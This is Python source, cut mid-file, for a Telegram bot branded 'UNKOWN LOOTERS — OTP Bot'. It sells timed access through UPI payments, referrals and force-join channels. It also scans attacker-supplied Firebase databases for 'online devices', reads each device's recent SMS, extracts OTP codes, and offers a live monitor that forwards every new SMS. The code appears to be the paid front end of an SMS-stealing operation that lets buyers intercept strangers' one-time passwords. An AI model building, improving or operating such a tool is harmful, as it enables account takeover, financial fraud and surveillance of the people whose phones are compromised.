            f"Label: {pkg.get('label','')}\n\n"
            "Naya format bhejein:\n"
            "`<price> <hours> [label]`",
            parse_mode="Markdown", reply_markup=admin_back_kb())
        return

    if data.startswith("admin_pkg_del:"):
        pkg_id = data.split(":", 1)[1]
        before = len(BUY_PACKAGES)
        BUY_PACKAGES[:] = [p for p in BUY_PACKAGES if str(p.get("id")) != str(pkg_id)]
        if len(BUY_PACKAGES) == before:
            await q.answer("Not found.", show_alert=True)
            return
        _save_packages()
        await q.edit_message_text(
            f"🗑 Package `{pkg_id}` removed.",
            parse_mode="Markdown", reply_markup=admin_packages_kb())
        return

    if data.startswith("admin_pkg_info:"):
        pkg_id = data.split(":", 1)[1]
        pkg = _get_package(pkg_id)
        if not pkg:
            await q.answer("Not found.", show_alert=True)
            return
        await q.edit_message_text(
            f"📦 *Package*\n\n"
            f"🆔 `{pkg['id']}`\n"
            f"💰 Price: `₹{pkg['price']:g}`\n"
            f"⏳ Hours: `{pkg['hours']:g}`\n"
            f"🏷 Label: `{pkg.get('label','')}`\n"
            f"Status: `{'Active' if pkg.get('active', True) else 'Off'}`",
            parse_mode="Markdown", reply_markup=admin_packages_kb())
        return

    # ---------- REFERRAL HOURS ----------
    if data == "admin_ref_hours":
        current = get_referral_hours()
        context.user_data["admin_action"] = "ref_hours"
        await q.edit_message_text(
            f"🎁 *Referral Hours*\n\n"
            f"Current: *1 Refer = `{current:g}` Hours*\n\n"
            f"Naye hours bhejein (number).\n"
            f"Example: `3` ya `1.5` ya `6`\n\n"
            f"Yahi value user text mein dikhegi aur "
            f"har successful refer par yahi hours milenge.",
            parse_mode="Markdown", reply_markup=admin_back_kb())
        return

    if data == "admin_join_bonus":
        current = get_joining_bonus_hours()
        status = "OFF (disabled)" if current <= 0 else f"{current:g} Hours"
        context.user_data["admin_action"] = "join_bonus"
        await q.edit_message_text(
            f"🎉 *Joining Bonus*\n\n"
            f"Current: *{status}*\n\n"
            f"Naye users ko pehli baar /start par ye hours milte hain.\n\n"
            f"Hours bhejein (number).\n"
            f"Example: `1` ya `2.5`\n"
            f"`0` bhejne par joining bonus 𝗢𝗙𝗙 ho jayega.",
            parse_mode="Markdown", reply_markup=admin_back_kb())
        return

    # ---------- UPI SETTINGS ----------
    if data == "admin_upi":
        upi = (UPI_CONFIG.get("upi_id") or "").strip()
        text = (
            "💳 *UPI Settings*\n\n"
            f"Current UPI: `{upi or 'Not set'}`\n"
            f"Payee Name: `{UPI_CONFIG.get('payee_name') or 'UNKOWN LOOTERS'}`"
        )
        await q.edit_message_text(text, parse_mode="Markdown",
                                  reply_markup=admin_upi_kb())
        return

    if data == "admin_upi_set":
        context.user_data["admin_action"] = "upi_set"
        await q.edit_message_text(
            "💳 *Set UPI ID*\n\n"
            "UPI ID bhejein.\n"
            "Example: `name@upi` ya `9876543210@paytm`",
            parse_mode="Markdown", reply_markup=admin_back_kb())
        return

    if data == "admin_upi_remove":
        UPI_CONFIG["upi_id"] = ""
        _save_upi_config()
        await q.edit_message_text(
            "✅ UPI removed.",
            reply_markup=admin_upi_kb())
        return

    # ---------- PAYMENT APPROVE / REJECT ----------
    if data.startswith("admin_pay_approve:"):
        pay_id = data.split(":", 1)[1]
        pref = PAYMENT_REQUESTS.get(pay_id)
        if not pref:
            await q.answer("Request not found.", show_alert=True)
            return
        if pref.get("status") != "pending":
            await q.answer(f"Already {pref.get('status')}.", show_alert=True)
            return
        hours = float(pref.get("hours") or 0)
        target_uid = int(pref.get("user_id"))
        seconds = int(hours * 3600)
        _ensure_user_record(target_uid)
        grant_access(target_uid, seconds)
        pref["status"] = "approved"
        pref["processed_at"] = time.time()
        pref["processed_by"] = uid
        _save_payments()
        try:
            if q.message.photo:
                await q.edit_message_caption(
                    caption=(q.message.caption or "") + "\n\n✅ APPROVED",
                    reply_markup=None)
            else:
                await q.edit_message_text(
                    f"✅ Payment `{pay_id}` approved.\n"
                    f"User `{target_uid}` got `{hours:g}` hours.",
                    parse_mode="Markdown", reply_markup=admin_back_kb())
        except Exception:
            pass
        try:
            await context.bot.send_message(
                chat_id=target_uid,
                text=_bold_blockquote(
                    "✅ 𝗣𝗔𝗬𝗠𝗘𝗡𝗧 𝗔𝗣𝗣𝗥𝗢𝗩𝗘𝗗\n\n"
                    f"⏳ 𝗬𝗼𝘂 𝗿𝗲𝗰𝗲𝗶𝘃𝗲𝗱 {hours:g} 𝗵𝗼𝘂𝗿𝘀 𝗮𝗰𝗰𝗲𝘀𝘀.\n"
                    f"📊 𝗔𝗰𝗰𝗲𝘀𝘀: {format_remaining_time(target_uid)}\n\n"
                    "📌 Send /start to continue."),
                parse_mode="HTML",
                reply_markup=connect_inline_kb(),
            )
        except Exception as exc:
            logger.warning("could not notify user %s of approval: %s", target_uid, exc)
        await q.answer("Approved ✅")
        return

    if data.startswith("admin_pay_reject:"):
        pay_id = data.split(":", 1)[1]
        pref = PAYMENT_REQUESTS.get(pay_id)
        if not pref:
            await q.answer("Request not found.", show_alert=True)
            return
        if pref.get("status") != "pending":
            await q.answer(f"Already {pref.get('status')}.", show_alert=True)
            return
        target_uid = int(pref.get("user_id"))
        pref["status"] = "rejected"
        pref["processed_at"] = time.time()
        pref["processed_by"] = uid
        _save_payments()
        try:
            if q.message.photo:
                await q.edit_message_caption(
                    caption=(q.message.caption or "") + "\n\n❌ REJECTED",
                    reply_markup=None)
            else:
                await q.edit_message_text(
                    f"❌ Payment `{pay_id}` rejected.",
                    parse_mode="Markdown", reply_markup=admin_back_kb())
        except Exception:
            pass
        try:
            await context.bot.send_message(
                chat_id=target_uid,
                text=_bold_blockquote(
                    "❌ 𝗣𝗔𝗬𝗠𝗘𝗡𝗧 𝗥𝗘𝗝𝗘𝗖𝗧𝗘𝗗\n\n"
                    "Aapki payment request reject ho gayi.\n"
                    "Agar issue hai to Contact Admin karein."),
                parse_mode="HTML",
                reply_markup=payment_submitted_kb(),
            )
        except Exception as exc:
            logger.warning("could not notify user %s of rejection: %s", target_uid, exc)
        await q.answer("Rejected ❌")
        return

    if data == "admin_channels":
        if REQUIRED_CHANNELS:
            lines = ["📋 *Force-Join Channels*\n"]
            for i, channel in enumerate(REQUIRED_CHANNELS, 1):
                lines.append(f"{i}. `{channel.get('label', channel.get('id'))}`")
            text = "\n".join(lines)
        else:
            text = "📋 *Force-Join Channels*\n\nNo channels configured."
        await q.edit_message_text(text, parse_mode="Markdown",
                                  reply_markup=admin_channels_kb())
        return

    if data == "admin_add_channel":
        context.user_data["admin_action"] = "add_channel"
        await q.edit_message_text(
            (
                f"{pe('pin')} <b>Add Force-Join Channel</b>\n\n"
                f"<b>Public:</b>\n<code>@mychannel</code>\n\n"
                f"<b>Private:</b> (bot must be admin)\n"
                f"<code>-1001234567890|Label|https://t.me/+Invite</code>\n\n"
                f"{pe('eyes')} Verify uses getChatMember — join-request "
                f"join request bhejna enough hai (approve optional)."
            ),
            parse_mode="HTML", reply_markup=admin_back_kb())
        return
    if data == "admin_broadcast":
        context.user_data["admin_action"] = "broadcast"
        await q.edit_message_text(
            "📢 *Broadcast*\n\n"
            "Broadcast message bhejein. Sabhi users ko send hoga.",
            parse_mode="Markdown", reply_markup=admin_back_kb())
        return

    if data.startswith("admin_remove_channel:"):
        try:
            index = int(data.split(":", 1)[1])
            removed = REQUIRED_CHANNELS.pop(index)
            _save_required_channels()
            await q.edit_message_text(
                f"✅ Removed: `{removed.get('label', removed.get('id'))}`",
                parse_mode="Markdown", reply_markup=admin_channels_kb())
        except (ValueError, IndexError):
            await q.answer("Invalid channel.", show_alert=True)
        return



# ============================================================
# BUY FLOW (USER)
# ============================================================
async def buy_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    if not q:
        return
    uid = q.from_user.id
    data = q.data or ""
    await q.answer()

    if data == "noop_buy":
        await q.answer("No packages available.", show_alert=True)
        return

    if data == "buy_back":
        context.user_data.pop("awaiting_payment_proof", None)
        context.user_data.pop("payment_pkg_id", None)
        access_msg = _bold_blockquote(
            f"{pe('warn')} ACCESS RESTRICTED\n\n"
            f"{pe('lock')} Your access has expired.\n\n"
            f"{referral_hours_text()}\n"
            f"{pe('diamond')} OR BUY A PACKAGE BELOW\n\n"
            f"{pe('announce')} YOUR REFERRAL LINK :\n"
            f"<code>https://t.me/{BOT_USERNAME}?start=ref_{uid}</code>\n\n"
            f"{pe('pin')} Share link or BUY to get access!")
        try:
            await q.edit_message_text(
                access_msg, parse_mode="HTML", reply_markup=access_expired_kb(uid))
        except Exception:
            await q.message.reply_text(
                access_msg, parse_mode="HTML", reply_markup=access_expired_kb(uid))
        return

    if data == "buy_packages":
        context.user_data.pop("awaiting_payment_proof", None)
        context.user_data.pop("payment_pkg_id", None)
        active = [p for p in BUY_PACKAGES if p.get("active", True)]
        if not active:
            text = _bold_blockquote(
                f"{pe('diamond')} BUY PACKAGES\n\n"
                "⚠️ Abhi koi package available nahi hai.\n"
                "Baad mein try karein.")
        else:
            lines = [
                "🛒 𝗕𝗨𝗬 𝗣𝗔𝗖𝗞𝗔𝗚𝗘𝗦\n",
                "Neeche se package choose karein:\n",
            ]
            for p in active:
                lines.append(
                    f"• {p.get('label') or p['id']} — ₹{p['price']:g} / {p['hours']:g}h"
                )
            text = _bold_blockquote("\n".join(lines))
        try:
            await q.edit_message_text(
                text, parse_mode="HTML", reply_markup=buy_packages_kb())
        except Exception:
            await q.message.reply_text(
                text, parse_mode="HTML", reply_markup=buy_packages_kb())
        return

    if data.startswith("buy_select:"):
        pkg_id = data.split(":", 1)[1]
        pkg = _get_package(pkg_id)
        if not pkg or not pkg.get("active", True):
            await q.answer("Package unavailable.", show_alert=True)
            return
        upi = (UPI_CONFIG.get("upi_id") or "").strip()
        if not upi:
            await q.answer("Payment UPI not configured. Contact admin.", show_alert=True)
            return
        pay_url = _build_upi_pay_url(pkg["price"], note=f"OTP-{pkg_id}")
        if not pay_url:
            await q.answer("UPI error.", show_alert=True)
            return
        qr_url = _qr_image_url(pay_url)
        caption = _bold_blockquote(
            "💳 𝗣𝗔𝗬𝗠𝗘𝗡𝗧\n\n"
            f"📦 Package: {pkg.get('label') or pkg_id}\n"
            f"💰 Amount: ₹{pkg['price']:g}\n"
            f"⏳ Access: {pkg['hours']:g} hours\n"
            f"🏦 UPI: {upi}\n\n"
            "1️⃣ QR scan karke pay karein\n"
            "2️⃣ Ya UPI app mein amount bhejein\n"
            "3️⃣ Phir 𝗦𝗨𝗕𝗠𝗜𝗧 𝗣𝗥𝗢𝗢𝗙 dabayein\n"
            "4️⃣ Screenshot + caption mein 12-digit UTR bhejein")
        try:
            await q.message.delete()
        except Exception:
            pass
        try:
            await context.bot.send_photo(
                chat_id=q.message.chat_id,
                photo=qr_url,
                caption=caption,
                parse_mode="HTML",
                reply_markup=buy_payment_kb(pkg_id),
            )
        except Exception as exc:
            logger.warning("QR send failed: %s", exc)
            await context.bot.send_message(
                chat_id=q.message.chat_id,
                text=caption + f"\n\n🔗 Pay link:\n<code>{html_escape(pay_url)}</code>",
                parse_mode="HTML",
                reply_markup=buy_payment_kb(pkg_id),
            )
        return

    if data.startswith("buy_submit:"):
        pkg_id = data.split(":", 1)[1]
        pkg = _get_package(pkg_id)
        if not pkg or not pkg.get("active", True):
            await q.answer("Package unavailable.", show_alert=True)
            return
        context.user_data["awaiting_payment_proof"] = True
        context.user_data["payment_pkg_id"] = pkg_id
        text = _bold_blockquote(
            "📤 𝗦𝗨𝗕𝗠𝗜𝗧 𝗣𝗥𝗢𝗢𝗙\n\n"
            f"💰 Amount: ₹{pkg['price']:g}\n"
            f"⏳ Hours: {pkg['hours']:g}\n\n"
            "📸 Payment ka 𝘀𝗰𝗿𝗲𝗲𝗻𝘀𝗵𝗼𝘁 bhejein\n"
            "📝 Image ke 𝗰𝗮𝗽𝘁𝗶𝗼𝗻 mein 𝟭𝟮-𝗱𝗶𝗴𝗶𝘁 𝗨𝗧𝗥 likhein\n\n"
            "Example caption: 123456789012")
        try:
            await q.edit_message_caption(
                caption=text, parse_mode="HTML",
                reply_markup=InlineKeyboardMarkup([
                    [styled_button("🔙 𝗖𝗔𝗡𝗖𝗘𝗟", "buy_packages", "danger")],
                ]))
        except Exception:
            try:
                await q.edit_message_text(
                    text, parse_mode="HTML",
                    reply_markup=InlineKeyboardMarkup([
                        [styled_button("🔙 𝗖𝗔𝗡𝗖𝗘𝗟", "buy_packages", "danger")],
                    ]))
            except Exception:
                await q.message.reply_text(
                    text, parse_mode="HTML",
                    reply_markup=InlineKeyboardMarkup([
                        [styled_button("🔙 𝗖𝗔𝗡𝗖𝗘𝗟", "buy_packages", "danger")],
                    ]))
        return


# ============================================================
# SMS VIEW
# ============================================================
async def _show_sms_safe(q, info: dict, device_id: str, updated_at: Optional[str] = None):
    """Fetch and display last N SMS for a device."""
    fb_url = info.get("fb_url", "")
    real_cid = info.get("real_cid", device_id)
    tag = info.get("fb_tag", "?")

    if not fb_url:
        parsed_tag, parsed_cid = _parse_prefixed(device_id)
        fb_url = _find_fb_url_by_tag(q.from_user.id, parsed_tag)
        if not fb_url:
            await _safe_edit_callback_message(
                q,
                "❌ *Device info missing.*\n\nPlease tap REFRESH.",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup([
                    [InlineKeyboardButton("🔄 REFRESH", callback_data="scan_active")],
                    [InlineKeyboardButton("🎲 GENERATE AGAIN", callback_data="generate_number")],
                ]))
            return
        real_cid = parsed_cid
        tag = parsed_tag

    try:
        await _safe_edit_callback_message(q, "⏳ Fetching SMS...")
    except Exception:
        pass

    pairs = await fetch_last_sms(fb_url, real_cid, limit=FB_MESSAGES_LIMIT)

    if not pairs:
        await _safe_edit_callback_message(
            q,
            f"📭 *No SMS records found.*\n\n"
            f"🌐 Firebase: `{tag}`\n"
            f"📱 Device: `{real_cid}`",
            parse_mode="Markdown",
            reply_markup=sms_view_kb(device_id))
        return

    lines = [f"📩 LAST {len(pairs)} SMS", "",
             "━━━━━━━━━━━━━━━━━━━━━━━",
             f"🌐 Firebase: {tag}",
             f"📱 Device: {real_cid}",
             "━━━━━━━━━━━━━━━━━━━━━━━"]
    circled_numbers = ("①", "②", "③", "④", "⑤")
    for i, (ts_key, m) in enumerate(pairs, 1):
        sender = _extract_msg_sender(m)
        body = _extract_msg_body(m)
        when = _extract_msg_time(m, ts_key)
        otp = _extract_otp(body)
        number = _extract_number(sender)
        if not body:
            body = "(no body)"
        number_label = circled_numbers[i - 1] if i <= len(circled_numbers) else f"{i}."
        
        # Add separator between SMS
        if i > 1:
            lines.append("━━━━━━━━━━━━━━━━━━━━━━━")
        
        lines.extend(["",
                      f"{number_label} ᴅᴇᴠɪᴄᴇ ɴᴀᴍᴇ: {sender}",
                      f"⏱️ ᴛɪᴍᴇ: {when}",
                      "〰️〰️〰️〰️〰️〰️〰️〰️〰️〰️",
                      f"{_otp_short_message(sender, body)}"])
        if otp:
            lines.append(f"🔑 ᴏᴛᴘ: `{otp}`")
    if updated_at:
        lines.extend(["",
                      "━━━━━━━━━━━━━━━━━━━━━━━",
                      "𝗨𝗽𝗱𝗮𝘁𝗲𝗱",
                      "━━━━━━━━━━━━━━━━━━━━━━━"])
    text = "\n".join(lines)
    
    # Send all SMS in single message (no separate chats)
    if len(text) > 3800:
        # If too long, split but keep in one message with ... continuation
        text = text[:3800] + "\n\n... (truncated - too many SMS)"
    
    await _safe_edit_callback_message(
        q, text, parse_mode="Markdown",
        reply_markup=sms_view_kb(device_id))


# ============================================================
# MENU CALLBACK
# ============================================================
async def menu_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()

    if q.data == "force_verify":
        await force_verify_callback(update, context)
        return

    if not await _require_access(update, context, edit_target=q.message):
        uid_check = q.from_user.id
        if uid_check in sms_monitor_state and uid_check not in ADMIN_IDS:
            stop_sms_monitor(uid_check)
        return

    uid = q.from_user.id
    touch_sms_monitor(uid)

    data = q.data
    sess = user_sessions.get(uid)

    if not sess:
        await q.edit_message_text(
            "⚠️ Session expired.\n\nSend /start again.",
            reply_markup=connect_inline_kb())
        return

    if data == "manage_firebase":
        context.user_data["awaiting_url"] = False
        sess["awaiting_fb_add"] = False
        await q.edit_message_text(
            f"🔗 *Manage Firebase*\n\n"
            f"Connected: {len(sess.get('fb_list', []))}/{MAX_FIREBASES}\n"
            f"Choose an action:",
            parse_mode="Markdown", reply_markup=manage_fb_kb(uid))
        return

    if data == "menu_back":
        stop_sms_monitor(uid)
        context.user_data["awaiting_url"] = False
        sess["awaiting_fb_add"] = False
        if not sess.get("fb_list"):
            await q.edit_message_text("Hii 👋\n\nWelcome to UNKOWN LOOTERS",
                                      reply_markup=connect_inline_kb())
            return
        await q.edit_message_text(
            f"🔗 *Connected Firebase*\n\n"
            f"📊 Total: {len(sess['fb_list'])}/{MAX_FIREBASES}\n\n"
            "Tap a Firebase to fetch online devices.",
            parse_mode="Markdown", reply_markup=manage_fb_kb(uid))
        return

    if data == "scan_active":
        stop_sms_monitor(uid)
        await q.edit_message_text("⏳ Scanning online devices...")
        await scan_and_show(update, context, edit_target=q.message)
        return

    if data == "device_list":
        # Don't stop monitor - show current device info
        uid = q.from_user.id
        touch_sms_monitor(uid)  # Keep monitor active
        
        current_device = sess.get("current_device")
        if current_device:
            # Show current device info
            await _show_device_view(q, sess, current_device)
        else:
            # No current device, show device list
            if not sess.get("devices"):
                await q.answer("No cached scan. Refreshing...", show_alert=False)
                await scan_and_show(update, context, edit_target=q.message)
                return
            if len(sess.get("devices", {})) <= 1:
                await q.edit_message_text("⏳ Scanning online devices...")
                await scan_and_show(update, context, edit_target=q.message)
                return
            await _show_cached_device_list(q, sess)
        return

    if data.startswith("scan_fb:"):
        stop_sms_monitor(uid)
        try:
            idx = int(data.split(":", 1)[1])
            if idx < 0 or idx >= len(sess.get("fb_list", [])):
                await q.answer("Invalid Firebase.", show_alert=True)
                return
            await q.edit_message_text("⏳ Scanning this Firebase...")
            await scan_and_show(update, context, edit_target=q.message, fb_idx=idx)
        except Exception as e:
            logger.error(f"scan firebase: {e}")
            await q.edit_message_text("❌ Scan failed. Please try again.")
        return

    if data.startswith("delete_fb:"):
        try:
            idx = int(data.split(":", 1)[1])
            fb_list = sess.get("fb_list", [])
            if idx < 0 or idx >= len(fb_list):
                await q.answer("Invalid Firebase.", show_alert=True)
                return
            removed = fb_list.pop(idx)
            fb_list = [(url, f"FB{i+1}") for i, (url, _) in enumerate(fb_list)]
            sess["fb_list"] = fb_list
            sess["active_fb_idx"] = min(sess.get("active_fb_idx", 0),
                                          max(0, len(fb_list) - 1))
            sess["devices"] = {}
            stop_sms_monitor(uid)
            await q.edit_message_text(
                f"🗑️ *Firebase Deleted*\n\n"
                f"Removed: `{removed[1]}`\n"
                f"Remaining: {len(fb_list)}/{MAX_FIREBASES}",
                parse_mode="Markdown",
                reply_markup=manage_fb_kb(uid) if fb_list else connect_inline_kb())
        except Exception as e:
            logger.error(f"delete firebase: {e}")
            await q.edit_message_text("❌ Delete failed.")
        return

    if data.startswith("fbnoop:"):
        try:
            idx = int(data.split(":", 1)[1])
            fb_list = sess.get("fb_list", [])
            if 0 <= idx < len(fb_list):
                sess["active_fb_idx"] = idx
                await q.answer(f"Opening {fb_list[idx][1]}...")
                await q.edit_message_text(
                    f"⏳ Scanning {fb_list[idx][1]} for online devices...",
                    parse_mode="Markdown")
                await scan_and_show(update, context, edit_target=q.message, fb_idx=idx)
            else:
                await q.answer("Invalid Firebase.", show_alert=True)
        except Exception as e:
            logger.error(f"open firebase: {e}")
            await q.answer("Firebase scan failed.", show_alert=True)
        return

    if data == "noop":
        await q.answer(f"Page {sess.get('device_page', 0)+1}")
        return

    if data.startswith("devpage:"):
        try:
            page = int(data.split(":", 1)[1])
            devices = sess.get("devices", {})
            items = list(devices.items())[:80]
            total_pages = max(1, (len(items) + DEVICES_PER_PAGE - 1) // DEVICES_PER_PAGE)
            if page < 0 or page >= total_pages:
                await q.answer("Invalid page.", show_alert=True)
                return
            sess["device_page"] = page
            await _show_cached_device_list(q, sess)
        except Exception as e:
            logger.error(f"device page: {e}")
            await q.answer("Page change failed.", show_alert=True)
        return

    if data.startswith("dev:"):
        device_id = data.split(":", 1)[1]
        await _show_device_view(q, sess, device_id)
        return

    if data.startswith("sms_refresh:") or data.startswith("sms:"):
        device_id = data.split(":", 1)[1]
        info = sess.get("devices", {}).get(device_id, {})
        if not info:
            parsed_tag, parsed_cid = _parse_prefixed(device_id)
            fb_url = _find_fb_url_by_tag(uid, parsed_tag)
            if fb_url:
                info = {
                    "fb_url": fb_url,
                    "fb_tag": parsed_tag,
                    "real_cid": parsed_cid,
                    "phone": "",
                    "online": True,
                    "raw": {},
                }
                sess.setdefault("devices", {})[device_id] = info
            else:
                await q.answer("Device not found. Please REFRESH.", show_alert=True)
                return
        if data.startswith("sms_refresh:"):
            sess.setdefault("sms_last_updated", {})[device_id] = datetime.now().strftime("%I:%M %p")
        updated_at = sess.get("sms_last_updated", {}).get(device_id)
        await _show_sms_safe(q, info, device_id, updated_at=updated_at)
        return

    if data.startswith("smsmon_stop:"):
        stop_sms_monitor(uid)
        device_id = data.split(':', 1)[1]
        await _show_device_view(q, sess, device_id)
        return

    if data.startswith("smsmon:"):
        device_id = data.split(":", 1)[1]
        info = sess.get("devices", {}).get(device_id, {})
        if not info:
            parsed_tag, parsed_cid = _parse_prefixed(device_id)
            fb_url = _find_fb_url_by_tag(uid, parsed_tag)
            if fb_url:
                info = {
                    "fb_url": fb_url,
                    "fb_tag": parsed_tag,
                    "real_cid": parsed_cid,
                    "phone": "",
                    "online": True,
                    "raw": {},
                }
                sess.setdefault("devices", {})[device_id] = info
            else:
                await q.answer("Device not found.", show_alert=True)
                return
        phone = info.get("phone") or "N/A"
        stop_sms_monitor(uid)
        baseline_fingerprints = set()
        try:
            baseline_pairs = await fetch_last_sms(
                info.get("fb_url", ""), info.get("real_cid", device_id), limit=50)
            baseline_fingerprints = {
                _msg_fingerprint(key, message) for key, message in baseline_pairs}
        except Exception as exc:
            logger.warning("manual SMS baseline unavailable: %s", exc)
        start_sms_monitor(
            context.bot, uid, q.message.chat_id, device_id,
            baseline_fingerprints=baseline_fingerprints,
            fb_url=info.get("fb_url", ""))
        await q.edit_message_text(
            "📨 *SMS Monitor Started*\n\n"
            f"📱 *Device:* `{info.get('real_cid', device_id)}`\n"
            f"📞 *Number:* `{phone}`\n\n"
            "⏱️ *Duration:* 5 minutes\n"
            "⚡ *Speed:* 1 sec polling\n\n"
            "🔔 Har naya SMS turant yahan forward hoga.",
            parse_mode="Markdown",
            reply_markup=sms_monitor_kb(device_id))
        state = sms_monitor_state.get(uid)
        if state is not None:
            state["monitor_message_id"] = q.message.message_id
        return


# ============================================================
# SCAN HELPER
# ============================================================
async def scan_and_show(update, context, edit_target=None, fb_idx=None):
    uid = update.effective_user.id
    sess = user_sessions.get(uid)
    if not sess or not sess.get("fb_list"):
        if edit_target:
            await edit_target.edit_text("⚠️ No Firebase connected. Send /start.")
        return
    if fb_idx is not None:
        sess["active_fb_idx"] = fb_idx
    prefetched = sess.pop("prefetched", {})
    devices_task = fetch_devices_all_firebases(
        sess["fb_list"], only_online=True, prefetched=prefetched)
    counts_task = fetch_counts_all_firebases(
        sess["fb_list"], prefetched=prefetched)
    devices, (online_count, offline_count, per_fb) = await asyncio.gather(
        devices_task, counts_task)
    online_count = len(devices)
    total_count = online_count + offline_count
    sess["devices"] = devices
    sess["mode"] = "online"
    sess["device_page"] = 0
    sess["online_count"] = online_count
    sess["offline_count"] = offline_count
    sess["total_count"] = total_count
    text = (f"📞 *DEVICES INFO*\n\n"
            f"🟢 ONLINE : {online_count}\n"
            f"🔴 OFFLINE : {offline_count}\n"
            f"📊 TOTAL : {total_count}\n"
            f"🔗 Firebase: {len(sess['fb_list'])}\n\n"
            "Tap a device below.")
    markup = (device_list_kb(devices, mode="online", page=0)
              if devices else firebase_connected_kb(uid))
    if edit_target:
        await edit_target.edit_text(text, parse_mode="Markdown", reply_markup=markup)
    else:
        await update.effective_message.reply_text(
            text, parse_mode="Markdown", reply_markup=markup)


# ============================================================
# MAINTENANCE LOOP
# ============================================================
async def _maintenance_loop(bot):
    loop_count = 0
    while True:
        try:
            await asyncio.sleep(ACCESS_CHECK_INTERVAL)
            loop_count += 1
            if loop_count % max(1, CLEANUP_INTERVAL // ACCESS_CHECK_INTERVAL) == 0:
                gc.collect()
            for uid, task in list(sms_monitor_tasks.items()):
                if task.done():
                    sms_monitor_tasks.pop(uid, None)
            for uid, task in list(admin_panel_live_tasks.items()):
                if task.done():
                    admin_panel_live_tasks.pop(uid, None)

            now = time.time()
            for uid in list(sms_monitor_state.keys()):
                if uid in ADMIN_IDS:
                    continue
                if not has_access(uid):
                    logger.info("[MONITOR] auto-stop uid=%s reason=access_expired", uid)
                    stop_sms_monitor(uid)
                    try:
                        await bot.send_message(
                            chat_id=uid,
                            text=_bold_blockquote(
                                "⛔ 𝗠𝗢𝗡𝗜𝗧𝗢𝗥 𝗦𝗧𝗢𝗣𝗣𝗘𝗗\n\n"
                                "⚠️ 𝗬𝗼𝘂𝗿 𝗮𝗰𝗰𝗲𝘀𝘀 𝗵𝗮𝘀 𝗲𝘅𝗽𝗶𝗿𝗲𝗱.\n\n"
                                "🔗 𝗥𝗲𝗳𝗲𝗿 𝗳𝗿𝗶𝗲𝗻𝗱𝘀 𝘁𝗼 𝗴𝗲𝘁 𝗺𝗼𝗿𝗲 𝗮𝗰𝗰𝗲𝘀𝘀.\n"
                                "📌 𝗦𝗲𝗻𝗱 /start 𝘁𝗼 𝗿𝗲𝘀𝘁𝗮𝗿𝘁."),
                            parse_mode="HTML",
                            reply_markup=connect_inline_kb())
                    except Exception as exc:
                        logger.info("could not notify revoked monitor %s: %s", uid, exc)

            if REQUIRED_CHANNELS:
                for uid in list(known_users):
                    joined, missing = await _check_required_channels(bot, uid)
                    previous = user_access_state.get(uid)
                    user_access_state[uid] = joined
                    if previous is True and not joined:
                        verified_access_users.discard(uid)
                        if uid in sms_monitor_state and uid not in ADMIN_IDS:
                            logger.info("[MONITOR] auto-stop uid=%s reason=channel_leave", uid)
                            stop_sms_monitor(uid)
                        referrer_id = await check_referred_user_left(uid)
                        if referrer_id:
                            try:
                                await bot.send_message(
                                    chat_id=referrer_id,
                                    text=_bold_blockquote(
                                        "⚠️ 𝗔𝗖𝗖𝗘𝗦𝗦 𝗥𝗘𝗩𝗢𝗞𝗘𝗗\n\n"
                                        "👤 𝗔 𝗿𝗲𝗳𝗲𝗿𝗿𝗲𝗱 𝘂𝘀𝗲𝗿 𝗹𝗲𝗳𝘁 𝘁𝗵𝗲 𝗰𝗵𝗮𝗻𝗻𝗲𝗹\n\n"
                                        "📌 𝗥𝗲𝗮𝘀𝗼𝗻 : Channel Leave\n\n"
                                        "🎁 𝗥𝗘𝗙𝗘𝗥 𝗔𝗚𝗔𝗜𝗡 𝗧𝗢 𝗚𝗘𝗧 𝗔𝗖𝗖𝗘𝗦𝗦"),
                                    parse_mode="HTML")
                            except Exception as exc:
                                logger.info(
                                    "could not notify referrer %s: %s", referrer_id, exc)
                            if referrer_id in sms_monitor_state and referrer_id not in ADMIN_IDS:
                                logger.info(
                                    "[MONITOR] auto-stop referrer uid=%s reason=referral_revoked",
                                    referrer_id)
                                stop_sms_monitor(referrer_id)
                        try:
                            await bot.send_message(
                                chat_id=uid,
                                text=_bold_blockquote(
                                    f"{pe('warn')} ACCESS RESTRICTED\n\n"
                                    f"{pe('pin')} Reason : Channel Leave\n\n"
                                    f"{pe('plane')} Rejoin all channels to continue."),
                                parse_mode="HTML",
                                reply_markup=_force_join_kb())
                            logger.info("access restricted uid=%s (channel leave)", uid)
                        except Exception as exc:
                            logger.info("could not notify restricted %s: %s", uid, exc)
        except asyncio.CancelledError:
            raise
        except Exception as e:
            logger.error(f"maintenance: {e}")


# ============================================================
# SHUTDOWN
# ============================================================
async def _post_stop(app):
    for task in list(sms_monitor_tasks.values()):
        if not task.done():
            task.cancel()
    if sms_monitor_tasks:
        await asyncio.gather(*sms_monitor_tasks.values(), return_exceptions=True)
    sms_monitor_tasks.clear()
    sms_monitor_state.clear()
    for task in list(admin_panel_live_tasks.values()):
        if not task.done():
            task.cancel()
    if admin_panel_live_tasks:
        await asyncio.gather(*admin_panel_live_tasks.values(), return_exceptions=True)
    admin_panel_live_tasks.clear()
    logger.info("Monitor loops cancelled.")


async def _telegram_error_handler(update: object, context: ContextTypes.DEFAULT_TYPE):
    error = context.error
    logger.error(
        "telegram handler error update=%s: %s",
        type(update).__name__, error,
        exc_info=(type(error), error, error.__traceback__) if error else None)


# ============================================================
# MAIN
# ============================================================
# ============================================================
# CHAT JOIN REQUEST (private channel — request enough, no approve needed)
# ============================================================
async def on_chat_join_request(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """User sent join request to a channel/group the bot admins."""
    req = update.chat_join_request
    if not req:
        return
    chat = req.chat
    user = req.from_user
    if not chat or not user:
        return
    chat_id = str(chat.id)
    # Also match by username if stored as @name
    username = f"@{chat.username}" if getattr(chat, "username", None) else None
    required_ids = {str(c.get("id")) for c in REQUIRED_CHANNELS}
    if chat_id not in required_ids and (not username or username not in required_ids):
        return
    record_join_request(chat_id, user.id)
    if username:
        record_join_request(username, user.id)
    logger.info(
        "[JOIN-REQ] uid=%s chat=%s title=%s — counted as force-join OK",
        user.id, chat_id, getattr(chat, "title", ""),
    )



def main():
    global bot_instance
    print("=" * 60)
    print("  UNKOWN LOOTERS — OTP Bot")
    print("  Channel: https://t.me/UNKOWN_LOOTERS")
    print(f"  Max Firebases: {MAX_FIREBASES}")
    print(f"  Global FBs: {len(global_fb_list)}")
    print(f"  Force-join: {len(REQUIRED_CHANNELS)}")
